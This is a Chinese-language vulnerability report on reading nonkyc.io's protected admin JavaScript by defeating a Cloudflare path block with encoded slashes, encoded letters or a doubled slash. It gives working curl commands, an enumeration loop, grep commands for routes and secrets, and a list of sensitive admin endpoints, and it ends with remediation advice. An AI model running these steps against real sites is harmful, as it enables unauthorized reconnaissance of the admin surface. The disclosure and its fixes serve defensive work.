# nonkyc.io 后台管理前端源码未认证泄露（CF 1006 路径规则编码绕过）

## 一句话
`/js/pages/admin/` 被 Cloudflare 边缘规则硬拦（403 + 17B `error code: 1006`），
但规则只匹配字面路径；把分隔符写成 `%2F`、字母写成 `%69`、或前置 `//`，
未认证即可 200 读到 12 个未混淆的后台页面脚本（约 1MB），
从中提取出 113 条 `/api/v1/admin/*` 与 `/admin/*` 路由及参数名。
管理 API 本身仍返回 401，故定性为**源码/暴露面泄露**，不是鉴权绕过。

## 前置条件
- 无需账号 / Cookie / Token；出口 IP 不限。
- 目标前置 Cloudflare，且对被保护路径返回固定小响应：`403`, `text/plain`, `content-length: 17`, 正文 `error code: 1006`。
  这个响应是 **CF 自己生成**的（不是源站 403/404 页），是本类绕过的关键特征。
- 客户端必须保留原始路径：`curl --path-as-is --noproxy '*'`
  （python 用 `http.client` 或 requests 且 `trust_env=False`）。
  否则 `%2F`/`%69` 会被客户端或本机代理归一化，回包仍是 403 → 假阴性。

## 复现步骤

### 0. 变量
```bash
H='https://<host>'          # 本例 https://nonkyc.io
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 1. 基线：证明该目录存在且被显式拦截
```bash
curl -sS --path-as-is --noproxy '*' -A "$UA" -D- -o /dev/null \
  "$H/js/pages/admin/user.page.js"
```
期望：
```
HTTP/2 403
content-type: text/plain; charset=UTF-8
content-length: 17

error code: 1006
```
若基线就是 200，说明没被规则保护，不构成绕过（只是静态源码可读）。

### 2. 编码绕过（三变体，选一命中即可）
```bash
# a) 路径分隔符百分号编码
curl -sS --path-as-is --noproxy '*' -A "$UA" -D- \
  "$H/js/pages/admin%2Fuser.page.js" -o user.page.js

# b) 路径中某个字母百分号编码（'i' -> %69）
curl -sS --path-as-is --noproxy '*' -A "$UA" -D- \
  "$H/js/pages/adm%69n/user.page.js" -o user.page.js

# c) 前置双斜杠
curl -sS --path-as-is --noproxy '*' -A "$UA" -D- \
  "$H//js/pages/admin/user.page.js" -o user.page.js
```
命中的响应（本目标实测）：
```
HTTP/2 200
content-type: application/javascript; charset=UTF-8
content-length: 344967
cf-cache-status: HIT
last-modified: Wed, 11 Nov 2026 21:27:53 GMT

"use strict";
function _regenerator() { ... registerPage('adminuser', ...)
```
三个变体内容完全一致（同 sha256），说明是同一份边缘缓存对象、只是规则匹配差异。

### 3. 枚举整个后台页面目录
文件名可由已读脚本里的 import / registerPage / 路由表推断，再逐个按同一绕过方式取：
```bash
for f in user doubleaccounts bugtracker reports dashboard pool users \
         deposits markets txlookup permissions assets; do
  curl -sS --path-as-is --noproxy '*' -A "$UA" \
    "$H/js/pages/admin%2F$f.page.js" -o "admin_$f.js" \
    -w "$f %{http_code} %{size_download}\n"
done
```
本目标实测 12/12 命中，体积（字节）：
user 344967 / doubleaccounts 121897 / bugtracker 116304 / reports 74816 /
dashboard 61026 / pool 54812 / users 52132 / deposits 42829 / markets 36654 /
txlookup 35069 / permissions 17851 / assets 15678。

### 4. 从源码提取攻击面
```bash
cat admin_*.js | grep -oE '/(api/v1/admin|admin)/[A-Za-z0-9_-]+' | sort -u
cat admin_*.js | grep -oiE 'secret|password|api[_-]?key|private[_-]?key|AKIA' | sort -u
```
本目标得到 **113 条唯一路由**，其中高危写动作包括：
- `/api/v1/admin/do-deleteuser`
- `/api/v1/admin/setadminperms` / `/api/v1/admin/loadadminperms`
- `/api/v1/admin/do-purgecache`
- `/api/v1/admin/do-clearsessions`
- `/api/v1/admin/marketpause`
- `/api/v1/admin/userlistadmin?`
- `/admin/reset2fa`
- `/admin/clearwithdrawhold`
- `/admin/getunreadcount`
给出的信息包含路径、HTTP 方法、参数名与字段语义（足以直接测绘管理面、构造后续鉴权测试用例）。

源码内硬编码凭据检索：`secret / password / api_key / private_key / AKIA` **零命中**。

### 5. 影响边界（必做，避免误报）
```bash
curl -sS --noproxy '*' -A "$UA" -D- "$H/api/v1/admin/users"   # 期望 401 Unauthorized
curl -sS --noproxy '*' -A "$UA" -D- "$H/admin/"                # 期望 401
```
两者均 401 → 管理功能鉴权仍生效，本漏洞是**源码与管理面清单泄露**（信息暴露），
不是未授权访问。报告时按 medium/info 定级，不要写成 auth bypass。

## 判据
- 基线：403 + 正文恰为 `error code: 1006`（17 字节）。
- 绕过：200 + `content-type: application/javascript` + 体积百 KB 级 + 内容为未混淆 JS。
- 影响：可从源码静态推出管理路由/参数，但直调管理 API 仍 401。

## 失败常见原因
1. 客户端/代理把 `%2F`、`%69` 归一化（缺 `--path-as-is` 或 `--noproxy '*'`）→ 永远看到 403。
2. 只编码了查询串，没编码路径段。
3. 目标换了 CDN/规则，基线正文不是 `error code: 1006`，说明规则不同，需重新确认。
4. 文件名靠猜失败 → 先取一个已知页面脚本，从其 import 列表/路由注册处拿同目录真实文件名。
5. CF 缓存过期或 last-modified 变化，体积与 sha256 会变，只用 content-type + 可解析 JS 作判据。

## 修复建议
- 后台页面脚本不应以静态文件形式公网可读；应在构建期打码/移出公网，或对 `/js/pages/admin/*` 做**归一化后**的路径匹配（CF 规则需同时匹配编码形式，或改用源站鉴权/WAF 归一化引擎）。
- 后台 SPA 静态资源建议按角色签发短期签名 URL，而非依赖边缘路径黑名单。